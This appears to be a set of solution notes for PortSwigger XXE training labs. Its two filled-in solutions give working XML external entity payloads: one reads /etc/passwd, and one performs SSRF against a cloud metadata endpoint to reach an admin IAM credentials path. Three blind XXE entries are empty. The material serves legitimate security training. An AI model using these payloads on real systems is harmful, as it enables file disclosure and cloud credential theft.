<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files):<br>Exploiting XXE using external entities to retrieve files

</summary>

- Solution

    1. Browse an item and check stock.
    2. Observe the requests made. There is a `POST` request handling XML data.
    3. Reformat (`tidy -xml -q`) and `ea`dit the request, as shown below.
        ```xml
        <?xml version="1.0" encoding="utf-8"?>
        <!DOCTYPE anything [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
        <stockCheck>
        <productId>1&xxe;</productId>
        <storeId>1</storeId>
        </stockCheck>
        ```

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf):<br>Exploiting XXE to perform SSRF attacks

</summary>

- Solution

    1. Browse an item and check stock.
    2. Observe the requests made. There is a `POST` request handling XML data.
    3. Reformat (`tidy -xml -q`) and `ea`dit the request, as shown below.
        ```xml
        <?xml version="1.0" encoding="utf-8"?>
        <!DOCTYPE anything [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
        <stockCheck>
        <productId>&xxe;</productId>
        <storeId>1</storeId>
        </stockCheck>
        ```
    4. Notice an endpoint in the response. *Iteratively update the URL in the DTD to explore the API until you reach `/latest/meta-data/iam/security-credentials/admin`*

</details>

## blind

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction):<br>Blind XXE with out-of-band interaction (Pro)

</summary>

******

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities):<br>Blind XXE with out-of-band interaction via XML parameter entities (Pro)

</summary>

******

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration):<br>Exploiting blind XXE to exfiltrate data using a malicious external DTD (Pro)

</summary>

******

</details>
